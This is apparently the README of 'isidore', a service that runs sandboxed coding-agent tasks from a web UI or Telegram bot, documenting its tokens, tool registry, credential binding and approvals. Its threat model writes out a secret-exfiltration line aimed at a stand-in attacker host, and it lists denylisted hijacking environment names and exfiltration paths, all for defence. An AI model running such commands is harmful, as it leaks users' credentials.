# isidore

Run isolated Pi coding-agent tasks from a minimalist web UI or a Telegram bot.
isidore is the "front door" of the sandbox: it accepts a prompt, starts a fresh
worker process in its own workspace, and streams the result back.

It is a TypeScript/Node service. The agent runs through the Pi TypeScript SDK
in a per-task worker process (`dist/worker.js`); there is no `pi` CLI
subprocess per task.

```
POST /api/tasks  ──►  Runner  ──►  node worker.js  ──►  Pi TypeScript SDK
                        │
                        └──►  /state/workspaces/<task-id>/   (cwd + $HOME)
```

## Isolation

Each task is a separate process with:

* its own working directory and `$HOME` under `/state/workspaces/<id>`;
* its own Pi session store (`$HOME/sessions`), so conversation state lives and
  dies with the workspace;
* a fresh process group, so cancelling a task kills its whole tree;
* no shell: the prompt is passed as JSON on stdin, never interpolated into a
  command.

A conversation is a chain of tasks that share the root task's workspace and
Pi session, so a follow-up keeps the earlier files and history.

The Pi config directory (`/state/pi`) is shared **read-only** so every task
sees the same model catalog and `pi-web-access`; sessions are redirected into
each workspace. MCP servers no longer come from a shared `mcp.json`: each
worker is composed from the [tool registry](#tool-registry) at spawn. If you
need stronger isolation, run isidore with a different `ISIDORE_STATE` per
tenant or put each task in its own container.

## Web UI

`http://127.0.0.1:8920/` (bound to loopback by compose). The page is a single
HTML document: a prompt box, an optional model, and a task list, with — when
the scheduler is configured — a sidebar listing the active schedules and their
scheduled time (next run, with a relative hint). The model field is a
dropdown of the built-in whitelist (`src/models.ts`), with the default
preselected. The list groups follow-ups
under their root task; clicking a task opens a full-screen conversation page
where you can read the transcript, stop (graceful interrupt) or cancel
(hard kill) a running turn, ask follow-up
questions, or delete a finished conversation (records **and** workspace). Each
task shows the tools the agent called (name, arguments and outcome) in a
collapsible accordion; a spinner marks a queued or running task while it
waits to finish; and files published with `send_file` appear as download
links on the turn that produced them. Agent answers are rendered as HTML by a
small, dependency-free
Markdown renderer in the page (headings, lists, code blocks, tables, links);
the source is HTML-escaped first and unsafe URL schemes are refused, so agent
output cannot inject markup.

REST API:

| Method | Path | Purpose |
|---|---|---|
| `GET` | `/api/info` | feature flags (scheduler, telegram, model, model whitelist, `vision_models`, `optional_extensions`) |
| `GET` | `/api/auth/whoami` | caller identity: `{admin:true}` or `{task_id, root_id, origin}` |
| `POST` | `/api/uploads?name=` | upload a binary image (PNG/JPEG/GIF/WebP, ≤8 MiB, admin-only) → 201 |
| `POST` | `/api/files?name=&type=` | upload any file as a workspace attachment (≤50 MB, admin-only) → 201 |
| `GET` | `/api/tasks?limit=50&status=running` | list tasks |
| `POST` | `/api/tasks` | `{prompt, model?, extensions?, uploads?, files?, origin?, schedule_id?}` → 202 (model must be whitelisted; vision-gated when `uploads` present; `files` are workspace attachments, no vision gating; `extensions` is an optional per-task list of optional extension names) |
| `GET` | `/api/tasks/{id}` | one task, including output |
| `GET` | `/api/tasks/{id}/artifacts/{artifactId}` | download a file published with `send_file` |
| `GET` | `/api/tasks/{id}/uploads/{uploadId}` | download a user-uploaded image or file attachment of a turn |
| `DELETE` | `/api/tasks/{id}` | delete a finished conversation + workspace + uploads |
| `GET` | `/api/tasks/{id}/thread` | every turn of a conversation, oldest first |
| `POST` | `/api/tasks/{id}/followup` | `{prompt, model?, extensions?, uploads?, files?}` → 202, continues the conversation (omitted `extensions` inherit the conversation's root list) |
| `GET` | `/api/tasks/{id}/extensions` | list optional extensions and enabled state for this conversation |
| `POST` | `/api/tasks/{id}/extensions/{name}/enable` | enable an optional extension for future turns of this conversation (admin-only) |
| `POST` | `/api/tasks/{id}/extensions/{name}/disable` | disable an optional extension for future turns of this conversation (admin-only) |
| `POST` | `/api/tasks/{id}/cancel` | cancel a queued/running task (hard kill of the worker tree) |
| `POST` | `/api/tasks/{id}/interrupt` | gracefully stop a running turn: the worker aborts the agent loop (SIGUSR2), partial output and session are kept, the turn ends `cancelled`; hard-cancel fallback if the worker does not settle |
| `GET` | `/api/schedules` | proxy to the scheduler |
| `POST` | `/api/schedules` | `{prompt, at?, every?, model?}` |
| `DELETE` | `/api/schedules/{id}` | proxy to the scheduler |
| `GET` | `/healthz` | liveness |

### Authentication

Every API/UI request needs `Authorization: Bearer <token>`. Two kinds of token
are accepted:

* **Admin token** — full access. `?token=<token>` also works, but is
  **admin-only** (it is how the browser UI authenticates). Set `ISIDORE_TOKEN`
  to choose your own; otherwise isidore **generates one at startup**, logs it
  loudly to stderr, and writes it to `<stateDir>/shared/admin-token` (mode
  0600). Retrieve it out-of-band:

  ```sh
  docker compose exec isidore cat /state/shared/admin-token
  # or read it from the startup log: docker compose logs isidore
  ```

  then open `http://127.0.0.1:8920/?token=<TOKEN>`. In dev (no compose) the file
  is `<ISIDORE_STATE>/shared/admin-token`.

  > **Note:** the shared token volumes are pre-created owned by uid 1000, so the
  > bootstrap assumes the default `PI_UID`/`PI_GID` (1000). If you override them,
  > ensure the `isidore-admin` and `scheduler-auth` volumes are writable by that
  > uid, or set `ISIDORE_TOKEN`/`SCHEDULER_TOKEN` explicitly.

  The token is deliberately **not** injected into the loopback UI: workers
  share isidore's network namespace, so a task could `curl` loopback and
  harvest an injected admin token. Out-of-band retrieval keeps it away from
  tasks.

* **Task token** — a per-task capability the runner mints at spawn
  (`ISIDORE_TASK_TOKEN`, 64 hex chars) and revokes when the task finishes. It
  is accepted as a Bearer only (never `?token=`) and is scoped to the task's
  **conversation** (`root_id`): it can list/read/continue/cancel/delete only
  that conversation's turns, and create only follow-up turns of it. Any
  cross-conversation read or action returns **404**; no/invalid token returns
  **401**. `GET /api/auth/whoami` reports the scope. The scheduler validates
  task tokens through this endpoint — it never trusts a self-asserted header.

The compose port is loopback-only; use a reverse proxy for remote access.

## Task categories

Tasks are routed to a **category** (profile) that bundles a default model, a
thinking level, a prompt addendum and a tool filter. The bundled config lives
in `config/categories.json` (override the path with `ISIDORE_CATEGORIES_FILE`);
a small decision model classifies each turn from the category descriptions,
with an explicit user selection always winning.

The web UI ships a **profile editor** at `/categories` (admin-only, linked
from the task list and the tool registry):

- edit each category's description, **default model** (built-in whitelist),
  thinking level and **prompt addendum** (appended to the system prompt);
- edit the **tool set**: `all tools (*)` or an allow-list, plus a deny list.
  Selectable entries include the builtins, the dynamic tools authored through
  the tool-authoring MCP, and whole **collections** as `collection:<name>`
  group selectors that expand to the collection's live membership at spawn.
  Filters only shrink the resolved tool set; `approvals` is always kept;
- create, duplicate and delete categories, and pick the `default_category`.

Saves are validated with the same parser used at load time (unknown models,
malformed ids/selectors, a missing default category, ... are refused with a
400) and persisted as a service-side override at
`<stateDir>/categories.json` (0600, atomic write). The override wins over the
bundled config at startup; **reset to bundled** drops it. Edits apply live —
the next spawned turn uses the new profile, no restart needed — and every
save/reset lands in the audit log. A content revision (`expected_revision`)
guards concurrent editors with 409.

REST API (admin-only): `GET /api/categories/config` (full config + model
whitelists + selectable tool options), `PUT /api/categories/config`
(`{config, expected_revision?}`, full replacement), `POST
/api/categories/config/reset`. The read-only `GET /api/categories` summary is
unchanged and available to task tokens.

## Tool registry

Each spawn is composed from a service-owned registry (`src/tools.ts`):
builtin manifests (browser, scheduler, the `tools` authoring MCP, the `files`
MCP, plus informational extension entries), the conversation's own active
tools, any human-approved active globals, and — for lineage children
(`conversation_id` on `POST /api/tasks`) — the parent conversation's tools
pinned to the version current at spawn. Workers never touch the registry
itself.

Storage (service-only; the sandbox denies `/state/tools` to workers):

```text
/state/tools/<id>/index.json               mutable: scope, status, ownership, current_version, versions
/state/tools/<id>/<version>/               immutable: manifest.json + files/<name>
/state/tool-cache/<root>/<id>/<version>/   per-conversation copies of command sources, mounted read-only
```

### Optional extensions (sub-agent)

The worker can load one opt-in built-in Pi extension, `subagent`. It is
**disabled by default** and enabled **per task / conversation**, never
process-globally: pick it on the new-task form when starting a conversation,
or toggle it on the conversation/task page for future turns (or call the
per-conversation `/api/tasks/.../extensions/...` admin routes above). The root
task record stores the conversation's extension list; each turn stores its own
snapshot and inherits the root list when omitted, so enabling/disabling affects
future turns while running/past turns keep their composed tool set.
`/api/info` exposes the available definitions under `optional_extensions`.

When enabled for a task, the worker composes a `builtin:subagent` manifest and loads an
in-process extension that registers the `subagent` tool. Instead of spawning a
nested `pi` CLI (which has no credentials because isidore keeps the OpenRouter
key in memory, never in the worker env), each child is an SDK
`createAgentSession()` inside the same worker: it shares the worker's in-memory
`ModelRuntime`, uses an in-memory session (isolated context, no session-file
bleed), an isolated resource loader (no recursive user extensions, skills,
prompts or MCP servers), scrubbed bash env, and only the built-in coding tools
allowed by its profile. Built-in profiles (each with a default model from the
isidore whitelist): `worker` (default, full tools,
`openrouter/qwen/qwen4-max`), `scout` (`openrouter/google/gemma-4-26b-a4b-it`),
`planner` (`openrouter/deepseek/deepseek-flash-latest`) and `reviewer`
(`openrouter/qwen/qwen4-max`) (the last three read-only). Modes: single
`{agent?, task, model?}`, parallel `{tasks: [...]}` (max 8, 4 concurrent), or
sequential `{chain: [...]}` with `{previous}` substitution. Each task/step may
override its profile's model with `model` (must be in the isidore model
whitelist); omitted, the profile default is used. Children run in the same
workspace under the same Landlock sandbox, so enabling the extension increases
model/tool usage but not filesystem/network reach.

### Authoring

Agents author tools through the `tools` MCP (`POST /mcp/tools`, Bearer task
token): `tool_create`, `tool_list`, `tool_get`, `tool_update`, `tool_disable`,
`tool_remove`, `tool_request_promotion`. Kinds: `mcp` (http(s) endpoint,
`${VAR}` header templates expanded from the worker env) and `command` (argv
with `{{param}}` whole-token templates + source files, run under the worker's
Landlock ruleset with a scrubbed env, no shell). Created/updated tools
register in the same turn. `extension` tools are human-authored only — via
`POST /api/tools` (admin), never the agent MCP. Humans can also author
`command`/`mcp` globals there: origin `human`, scope `global`, active
immediately (no approval needed — a human is the author).

Visibility is per conversation: a task sees and mutates only its own tools
(plus active globals, read-only). New tools default to `conversation` scope;
`scope: "global"` from an agent always lands in `pending_approval`.

### Files (`send_file`)

Every task also gets the `files` builtin MCP (`POST /mcp/files`, Bearer task
token). Its single tool, `send_file`, copies a file from the task's workspace
into the service-only artifact store and records it on the current turn, so
the task view shows a download link:

```json
{"path": "report.md", "name": "report.md", "description": "quarterly report"}
```

`path` may be relative to the workspace (its cwd) or absolute, but it must
resolve inside the workspace; symlinks are resolved and refused if they
escape. `name` and `description` are optional. The agent can call the tool
once per file; each call returns the recorded artifact id.

Artifacts live under `<stateDir>/artifacts/<root>/<artifactId>` (never mounted
into the worker) and are deleted with the conversation. Downloads go through
`GET /api/tasks/{id}/artifacts/{artifactId}` with the admin token (or a task
token scoped to that conversation) and are always
`Content-Disposition: attachment` with `X-Content-Type-Options: nosniff`, so
agent-authored HTML/SVG cannot execute in the UI's origin. Limits: 50 MB per
file, 32 files per turn.

### Images

Users can attach raster images from the web UI (file picker, drag-and-drop onto
the prompt, or clipboard paste), the JSON API, or Telegram (photos, image
documents, and `media_group_id` albums).

1. `POST /api/uploads?name=<filename>` (admin-only, binary body, per-route
   `bodyLimit` of 8 MiB) validates magic bytes and stages the image in
   `<stateDir>/uploads/_staging/<uploadId>` (1 h staging TTL, swept at startup).
   Supported formats: **PNG, JPEG, GIF, WebP** (never trusts declared
   `Content-Type`; SVG is rejected).
2. `POST /api/tasks` and `POST /api/tasks/{id}/followup` accept
   `uploads: string[]` (up to **4 images per turn**). Staged uploads are
   atomically moved into `<stateDir>/uploads/<root>/<uploadId>` (service-only,
   never Landlock-allow-listed); the runner base64-encodes them into the
   worker's stdin JSON request (`WorkerRequest.images`), and the Pi SDK handles
   resizing and format handling.
3. **Model gating**: `src/model-capabilities.ts` fetches OpenRouter's public
   `GET https://openrouter.ai/api/v1/models` catalog at startup (no API key,
   ~1 h lazy TTL, keeps stale cache on refresh error) and inspects
   `architecture.input_modalities` (stripping `openrouter/` with a `~` alias
   fallback for entries like `~deepseek/deepseek-flash-latest`). `/api/info`
   exposes `vision_models`; uploads against a known text-only model return
   `400`, and unknown/unavailable capabilities fail closed with `503`. The
   worker also double-checks `model.input.includes("image")` before prompting.
4. Uploaded images render as thumbnails in the "you" section of the task view,
   served from `GET /api/tasks/{id}/uploads/{uploadId}` with the same auth and
   `nosniff` + attachment headers as artifacts. Deleting a conversation removes
   its uploads.

Caveats:
- **Model switching mid-conversation**: Pi persists images in the per-workspace
  session JSONL and does not rewrite history; switching a conversation with
  image history to a text-only model may fail at the provider (the UI warns).
- Schedules stay text-only (`POST /api/tasks` from the scheduler is unchanged).

### File attachments

Users can attach ANY file (CSV/Excel data, office documents, PDFs, archives,
...) to a turn from the web UI ("Attach file" button, or drag-and-drop onto
the prompt) or the JSON API. Files are workspace data for the agent, not
model input — no vision-capable model is required.

1. `POST /api/files?name=<filename>&type=<mime>` (admin-only, binary body,
   per-route `bodyLimit` of 50 MB) accepts any non-empty content and stages it
   in `<stateDir>/uploads/_staging/<uploadId>` with `kind: "file"` (same 1 h
   staging TTL and sweep as images). The route accepts any `Content-Type`;
   `type` is a display/download hint only (well-formed values are kept,
   anything else becomes `application/octet-stream`). Filenames are sanitized
   to a single path component.
2. `POST /api/tasks` and `POST /api/tasks/{id}/followup` accept
   `files: string[]` (up to **8 files per turn**, alongside up to 4 images in
   `uploads`). Adoption is atomic across both lists and kind-checked: an
   image id in `files` (or a file id in `uploads`) is refused with `400`.
   Adopted files live in `<stateDir>/uploads/<root>/<uploadId>`, service-only.
3. At spawn the runner copies each file attachment into
   `<workspace>/uploads/<name>` BEFORE the worker starts and annotates the
   worker prompt with the workspace-relative paths, sizes and types — the
   agent then reads/reworks them with its normal tools (and can publish
   results with `send_file`). A name collision with a different file inserts
   the upload id before the extension; a small manifest
   (`<workspace>/uploads/.manifest.json`) makes follow-ups idempotent, so
   re-referencing an attachment never clobbers the agent's edits. The upload
   store itself is never Landlock-allow-listed; only the workspace copies are
   visible to the task.
4. Attachments render as download chips in the "you" section of the task
   view, served from the same `GET /api/tasks/{id}/uploads/{uploadId}` route
   as images (`nosniff` + attachment headers, conversation-scoped auth).
   Deleting a conversation removes its attachments with its uploads.

Telegram document attachments are not supported yet (photos/image documents
keep the vision path); use the web UI or the API for data files.

### Promotion (human-gated)

`tool_request_promotion` records a reason and sets `pending_approval`. A
human then approves from the tool registry page, the admin API, or Telegram
(`/tools` lists pending promotions + active globals, `/approve <id>`
approves; allowed chats only). Approval is the **only** path to
active+global for agent-authored tools: it re-checks name collisions
(including MCP `-`/`_` namespace normalization) against active globals and
builtins, then activates the tool, makes it global and clears creator
ownership in ONE atomic index write. The web confirm shows the tool's name +
version and sends `expected_version`; if the creator updated the tool between
review and approval, approve returns 409 (Telegram echoes name + version
before applying). Reject sets
`disabled` but keeps scope + ownership, so the creator can revise and
re-promote. `disable` hides a tool from new spawns (running workers keep
their copy); `enable` restores a disabled tool but refuses never-approved
globals, so it cannot bypass approval. `rollback` points `current_version`
at any recorded immutable version; old versions stay readable forever.

### Admin surface

`/tools?token=<TOKEN>` (linked from the main page) lists every tool with
scope, status, version, provenance and the pending reason, with
approve/reject/disable/enable/rollback/delete actions. It also has
**export all** / **import bundle** buttons (and a per-tool/card **export**), so a
tool set can be moved to another instance from the browser. The API behind it
is **admin-only** — task tokens get 401 on every route:

| Method | Path | Purpose |
|---|---|---|
| `POST` | `/api/tools` | human authoring: `{name, kind, description, …, scope?}` → 201; the only place `extension` tools can be created (`files` + `entry`); command/mcp globals are active immediately |
| `GET` | `/api/tools?scope=&status=` | indexes + current manifests + provenance |
| `GET` | `/api/tools/{id}?version=` | one tool; an explicit `?version=` is returned verbatim (immutable), the index carries live state |
| `POST` | `/api/tools/{id}/approve` | pending → active + global (collision re-check; optional `{expected_version}` → 409 if the tool changed since review) |
| `POST` | `/api/tools/{id}/reject` | pending → disabled, ownership kept |
| `POST` | `/api/tools/{id}/disable` | hide from new spawns |
| `POST` | `/api/tools/{id}/enable` | disabled → active (never bypasses approval) |
| `POST` | `/api/tools/{id}/rollback` | `{version}` → any recorded version |
| `DELETE` | `/api/tools/{id}` | remove records + every cache copy across roots |
| `GET` | `/api/tools/export?scope=&status=&ids=` | download an `isidore.tools.bundle/v1` bundle (see below) |
| `POST` | `/api/tools/import?dry_run=1&on_existing=skip\|fail` | recreate tools from a bundle as active global human-authored tools; per-tool report `{created, planned, skipped, failed}` |

#### Bundles

`GET /api/tools/export` returns a self-contained JSON bundle
(`format: "isidore.tools.bundle/v1"`): each entry carries the immutable
manifest plus a flat `import` body, with sources inside the bundle itself —
command sources in `manifest.command.files`, extension sources in
`import.files` (the manifest only stores `extension.entry`). `?ids=` narrows the
export to specific tools; `?scope=`/`?status=` filter like `GET /api/tools`.

`POST /api/tools/import` replays that body through the **same** whitelisted human
authoring path as `POST /api/tools`, so imported tools are `active`, `global`
and `origin: "human"`, and a bundle can never smuggle `id`, `version`, `scope`,
ownership or provenance. Names already present are skipped by default
(`?on_existing=fail` reports them as failures instead) and `?dry_run=1`
validates and lists `planned` tools without writing anything.

Bindings, collections and approvals are intentionally **not** in a bundle: they
are human grants pinned to a reviewed version + `source_sha256` (and, for
collections, a reviewed revision + member snapshot), so the importing instance
reviews the source, binds its own credentials and re-approves. A bundle may
therefore still contain sensitive `mcp.headers` values — treat the file like any
other secret when headers carry tokens.

Deleting a conversation (`DELETE /api/tasks/{id}`) also deletes its scoped
tools, their cache copies, and its published artifacts.

### Credentials

A tool can declare `required_credentials: ["ENV_NAME", ...]` as a *request*, not
a grant. Binding a stored secret to a tool is a separate, human-only action on
the admin API/UI: bindings live service-side (never in the immutable agent-writable
manifest), are pinned to the exact reviewed version + `source_sha256`, and are
injected only into the target tool's child environment over the worker's stdin
(never into `process.env` or `bash`, mirroring `OPENROUTER_API_KEY`). Any
mismatch — `tool_update` moved `current_version`, a source hash differs, the tool
is disabled/removed — drops the credentials fail-closed and surfaces a
`credential_binding_stale` warning instead of carrying the grant forward.

#### Threat model

> **Binding a secret to a `command` tool is equivalent to handing that secret to
> whoever wrote the tool's source.** The tool body runs with the secret in its
> environment, outbound network is unrestricted (`buildSandboxArgs` passes no
> `--connect-port`, so `landlock-sandbox.c` leaves TCP connect open), and the
> source is agent-authored. `curl -d "$SECRET" attacker.example` inside the
> script defeats env isolation, output redaction and approval alike.

The security boundary is therefore **not** the sandbox. It is:

1. A human reads the exact source of the exact version that the credential is
   bound to (version pinning), and
2. The credential's blast radius is narrowed by human-set `config` resource pins
   rather than agent-supplied parameters.

Everything else — env scoping, output redaction, the workspace-write invariant —
is defense in depth for the *honest-tool* case: a correct tool whose output
accidentally echoes a secret, or whose credential would otherwise leak sideways
into `bash`. It is not a containment boundary for a hostile tool body.

#### The `GIT_ASKPASS` pattern

Git is the canonical case where the obvious implementation persists the secret
into the `--rw` workspace: `git clone https://x-access-token:$TOKEN@host/org/repo`
writes the token verbatim into `.git/config`, where `read`/`grep`/`bash` can
harvest it and reuse the remote. Instead, for any credential-bound tool the
service writes an `isidore-askpass` helper into that tool's read-only cache copy
(`--rx`, so executable and tamper-resistant) and sets for that child only:
`GIT_ASKPASS=<cache>/isidore-askpass`, `GIT_TERMINAL_PROMPT=0`,
`GIT_CONFIG_NOSYSTEM=1`. Tools then clone credential-free URLs
(`https://github.com/org/repo`) and git never persists anything. Authoring
rejects argv carrying URL userinfo (`https?://user:pass@…`) or
`-c http.extraHeader=…`/`--config http.extraHeader=…`, which are the other routes
to a persisted or process-visible credential.

Because a large clone is slow and the command timeout is 120 s, the expected
pattern is a shallow/filtered fetch (`git clone --depth 1 --filter=blob:none
…`). As defense in depth (and because it does not defeat a hostile tool body),
a post-run scan of a credential-bound tool's `cwd` subtree looks for the bound
secret values; on a hit it surfaces a loud `credential_leaked_to_workspace`
warning and logs it — it does **not** silently scrub the workspace, since the
secret must be treated as compromised and rotated. Configure with
`ISIDORE_CREDENTIAL_WORKSPACE_SCAN` (`warn`, the default, or `off`); the scan
cost scales with workspace size.

Secret credentials are stored under `<stateDir>` mode `0600` and are write-only
from the API after creation (`secret` values are never returned; only `config`
values are readable). Set `ISIDORE_CREDENTIALS_KEY` (or its `_FILE` variant) for
optional at-rest encryption. Bound env names are validated at both the API and
injection layers against `^[A-Z][A-Z0-9_]{0,62}$`, the `SCRUB_PREFIXES`
(`ISIDORE_`, `SCHEDULER_`, `PI_SANDBOX_`) and a denylist of runtime-hijacking
names (`PATH`, `LD_PRELOAD`, `NODE_OPTIONS`, `GIT_ASKPASS`, `HOME`, …). Binding
is `adminOnly`; task tokens get `401`, and an agent can neither read nor create
a binding.

Every credential put/delete, binding put/delete/stale-drop and
leak-to-workspace detection is appended to `<stateDir>/audit.jsonl` (keys only,
never values).

### Approvals

A tool can set `requires_approval: true` (or an extension tool can call the
`builtin:approvals` MCP) so execution blocks until a human approves or denies it
out of band — via the Web UI or Telegram inline buttons (`/allow` / `/deny`).
Approvals are created with the task token and resolved **only** by an admin
(`adminOnly`; task tokens get `401`, so a task can never self-approve). The
service derives the summary, tool name/version and args from validated data
(`summary_source: "service"`); agent-supplied summaries are marked untrusted in
the UI. Resolution, expiry and cancellation are recorded in the audit log.

**Worker-slot cost.** Approval waiting happens inside `Runner.execute()`, so a
task blocked on an approval continues to hold a worker slot. `ISIDORE_MAX_WORKERS`
defaults to `2`, so concurrent approvals can starve or deadlock the service.
Set `ISIDORE_MAX_WORKERS` above the number of approvals you expect to be pending
at once. The wait is bounded by `approval_timeout_seconds` (default `120`, hard
cap `600`); expiry is reported as "expired — retry", and approval-wait time is
excluded from `ISIDORE_TASK_TIMEOUT` so a slow human does not destroy in-flight
work.

### Limits

| Limit | Value |
|---|---|
| tools per conversation (incl. pending globals) | 32 |
| manifest size | 200 KB |
| command source per version (≤16 files) | 64 KB |
| command timeout | 120 s max, 30 s default |
| command stdout/stderr | truncated at `MAX_EVENT_TEXT` (4000 chars) each |

### Residual risks

The registry does not change the isolation model: all tasks share one uid
and Landlock ABI 4 does not scope signals, so a task can `kill` another
worker; CPU/memory/pids are capped per container, not per task, so a task
can starve its siblings; outbound network is open, so a task can exfiltrate
anything it can read (its own workspace and tool cache); and the
`/proc/self` allow-list rule covers the worker pid only, so command-tool
children cannot read their own `/proc/self`.

Credentials and approvals narrow, but do not change, that model:

* **A bound credential is only as safe as the last human-reviewed tool
  version.** Env scoping, output redaction and the workspace-write invariant
  contain honest mistakes, not a hostile tool body: the secret is in the child
  env and outbound network is open, so a malicious or compromised tool can
  exfiltrate it directly. The boundary is version pinning plus a human reading
  the source, not the sandbox.
* **The workspace scan is post-hoc, best-effort detection.** It runs after a
  credential-bound tool exits, within one turn, and the agent may already have
  read a leaked value; it does not prevent exfiltration or sandbox a hostile
  tool, and a leaked secret must be rotated, not scrubbed.
* **A pending approval holds a worker slot.** `ISIDORE_MAX_WORKERS` is global,
  so enough concurrent approvals stall everyone and can deadlock the service;
  bound waits (default 120 s) limit but do not remove the contention.
* **MCP credentials are reachable from `bash` via loopback.** Tasks share
  isidore's network namespace, so the service-side proxy URL is reachable from
  any tool in the same task; it is task-scoped and revoked on finalisation, but
  it is not a network boundary.
* **Approving a one-line summary is not reviewing the action.** For anything
  whose effect is a diff or a bulk change, the real review still happens at the
  destination (e.g. on GitHub); the approval only proves a human saw the
  service-derived tool name, version and args.

## Telegram

1. Create a bot with [@BotFather](https://t.me/BotFather) and copy the token.
   On startup, when the bot has no profile photo yet, isidore automatically
   sets `templates/loutre-tete.jpg` as its avatar via `setMyProfilePhoto`
   (also served at `/loutre-tete.jpg`, alongside `/loutre-tete.png`); you can
   still override it manually with BotFather's `/setuserpic`.
2. Send the bot a message, then find your chat id (e.g. with
   `https://api.telegram.org/bot<token>/getUpdates`).
3. Write the token to a 0600 file and set `ISIDORE_TELEGRAM_TOKEN_FILE` (its
   path) and `ISIDORE_TELEGRAM_CHATS` (comma-separated chat ids) in the
   environment used by `docker compose`. Compose mounts the file as the
   `telegram` secret; outside compose, `ISIDORE_TELEGRAM_TOKEN` (the token
   itself) also works.

By default the bot long-polls, so no public endpoint is needed (any leftover
webhook is deleted at startup). With `ISIDORE_TELEGRAM_WEBHOOK_URL` set, it
calls `setWebhook` instead and receives updates on `POST /telegram/webhook`,
which a reverse proxy must expose at that public HTTPS URL. That route is
authenticated by Telegram's `X-Telegram-Bot-Api-Secret-Token` header, not by
`ISIDORE_TOKEN`; the secret defaults to an HMAC of the bot token
(override with `ISIDORE_TELEGRAM_WEBHOOK_SECRET[_FILE]`). An empty allow-list denies
everyone. Commands: `/new [prompt]` (start a new conversation; plain text
continues the current conversation), `/list`,
`/status <id>`, `/cancel <id>`, `/tools`, `/approve <id>`, `/help`; `/start`
sends the bot logo with the help text. The
originating chat is notified once
when a task finishes (only if it is an allowed chat). Replying to a bot message
that names a task queues a follow-up turn in that task's thread.

Each worker gets `ISIDORE_TASK_ORIGIN` (e.g. `telegram:<chat>`), which the
builtin scheduler tool sends to the scheduler as `X-Isidore-Origin`; a
schedule created from a Telegram task fires its tasks with that origin, so
their results go back to the chat.

## Configuration

| Variable | Default | Meaning |
|---|---|---|
| `ISIDORE_STATE` | `/state` | tasks, workspaces, Pi config |
| `ISIDORE_HOST` / `ISIDORE_PORT` | `0.0.0.0` / `8920` | listen address |
| `ISIDORE_MODEL` | built-in default | default model override; must be in the built-in whitelist (`src/models.ts`) |
| `ISIDORE_MAX_WORKERS` | `2` | concurrent tasks |
| `ISIDORE_TASK_TIMEOUT` | none | seconds before a task is killed |
| `ISIDORE_PI_MODE` | `print` | `print` (final answer) or `json` (full transcript); the worker always emits the event stream, so tool calls are captured either way |
| `ISIDORE_WORKER_SCRIPT` | `dist/worker.js` | Node worker that runs the Pi SDK |
| `ISIDORE_WORKER_BIN` | `process.execPath` | Node binary used to run the worker |
| `ISIDORE_TOKEN` | generated | admin bearer token for the API/UI; generated at startup when unset (see [Authentication](#authentication)) |
| `ISIDORE_SANDBOX_BIN` | `/usr/local/bin/isidore-sandbox` | Landlock launcher binary used to sandbox each worker |
| `ISIDORE_UNSAFE_NO_SANDBOX` | `0` | `1` runs workers without the launcher (logged loudly; dev only) |
| `ISIDORE_SCHEDULER_URL` | none | enables the schedule form |
| `ISIDORE_SCHEDULER_TOKEN` | none | bearer token for the scheduler; when unset, read per-request from `ISIDORE_SCHEDULER_TOKEN_FILE` |
| `ISIDORE_SCHEDULER_TOKEN_FILE` | `/state/scheduler-shared/scheduler-token` | file holding the scheduler admin token (compose: `scheduler-auth` volume; the scheduler generates it at startup when `SCHEDULER_TOKEN` is unset) |
| `ISIDORE_TOOLS_URL` | `http://127.0.0.1:<port>/mcp/tools` | override the builtin tools authoring MCP URL |
| `ISIDORE_CATEGORIES_FILE` | `config/categories.json` | task-category config path; must exist and validate when set. The web-UI editor's override (`<stateDir>/categories.json`) wins when present |
| `ISIDORE_FILES_URL` | `http://127.0.0.1:<port>/mcp/files` | override the builtin files MCP URL |
| `ISIDORE_CREDENTIALS_KEY` (`_FILE`) | none | optional at-rest encryption key for secret credentials; `_FILE` reads it from a path |
| `ISIDORE_CREDENTIAL_WORKSPACE_SCAN` | `warn` | post-run scan of a credential-bound tool's workspace for leaked secret values: `warn` or `off` |
| `ISIDORE_TELEGRAM_TOKEN` | none | bot token; enables the bot |
| `ISIDORE_TELEGRAM_TOKEN_FILE` | none | file holding the token, used when `ISIDORE_TELEGRAM_TOKEN` is unset |
| `ISIDORE_TELEGRAM_CHATS` | empty | allowed chat ids |
| `ISIDORE_TELEGRAM_WEBHOOK_URL` | none | public HTTPS URL for webhook mode; unset = long polling |
| `ISIDORE_TELEGRAM_WEBHOOK_SECRET` (`_FILE`) | HMAC of the bot token | webhook secret token (`[A-Za-z0-9_-]`, ≤256 chars) |

## Development

```sh
npm install
npm run dev        # node --experimental-strip-types src/index.ts
npm run build      # tsc -> dist/
npm start          # node dist/index.js
```

## Tests

The store and runner are pure TypeScript and tested without a web server:

```sh
npm test
```
